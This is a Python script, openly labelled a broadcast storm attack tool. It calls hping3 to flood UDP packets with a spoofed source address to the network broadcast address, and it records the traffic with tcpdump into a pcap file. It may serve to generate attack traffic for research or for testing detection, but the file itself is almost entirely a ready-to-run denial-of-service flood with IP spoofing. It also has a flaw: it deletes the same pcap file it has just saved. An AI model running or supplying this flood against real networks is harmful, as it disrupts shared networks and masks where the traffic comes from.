import os
import subprocess
import signal
import time
import argparse
from scapy.all import wrpcap, rdpcap

def run_hping3_flood(spoof_address, payload_length, port):
    # Command to execute hping3
    hping3_command = [
        'sudo', 'hping3',
        '--flood', '--udp', '-p', str(port),
        '--spoof', spoof_address,
        '-d', str(payload_length),
        '255.255.255.255'
    ]

    # File to capture tcpdump output
    tcpdump_output_file = f"./output/Broadcast_Storm_{spoof_address}_{port}.pcap"

    # Command to execute tcpdump
    tcpdump_command = [
        'sudo', 'tcpdump',
        '-i', 'wlan0',
        'udp and dst port', str(port),
        '-w', tcpdump_output_file
    ]

    try:
        # Start tcpdump to capture packets
        tcpdump_process = subprocess.Popen(tcpdump_command)
        print(f"Started the packet capturing: Refer {tcpdump_output_file} for detail analysis")

        # Give tcpdump a moment to start
        time.sleep(1)

        # Start hping3 to flood packets
        hping3_process = subprocess.Popen(hping3_command, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        print(f"Started Broadcast Storm Attack")

        def signal_handler(sig, frame):
            print("\nCtrl+C pressed: Stopping Broadcast Storm Attack and saving pcap file...")

            # Stop hping3
            hping3_process.send_signal(signal.SIGINT)
            hping3_process.wait()
            print("Attack Stopped.")

            # Stop tcpdump
            tcpdump_process.terminate()
            tcpdump_process.wait()
            print("Packet Capture Stopped.")

            # Ensure the output directory exists
            output_dir = './output'
            os.makedirs(output_dir, exist_ok=True)

            # Read packets from tcpdump output file
            packets = rdpcap(tcpdump_output_file)

            # Save packets to pcap file
            pcap_filename = os.path.join(output_dir, f"Broadcast_Storm_{spoof_address}_{port}.pcap")
            wrpcap(pcap_filename, packets)
            print(f"Packets saved to {pcap_filename}")

            # Remove temporary tcpdump file
            os.remove(tcpdump_output_file)

            exit(0)

        signal.signal(signal.SIGINT, signal_handler)

        # Wait for hping3 process to complete
        hping3_process.communicate()

    except Exception as e:
        print(f"An error occurred: {str(e)}")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Broadcast Storm Attack Script")
    parser.add_argument("spoof_address", type=str, help="Source Spoofed IP address")
    parser.add_argument("payload_length", type=int, help="UDP Payload Length")
    parser.add_argument("port", type=int, help="Target Port")

    args = parser.parse_args()

    run_hping3_flood(args.spoof_address, args.payload_length, args.port)
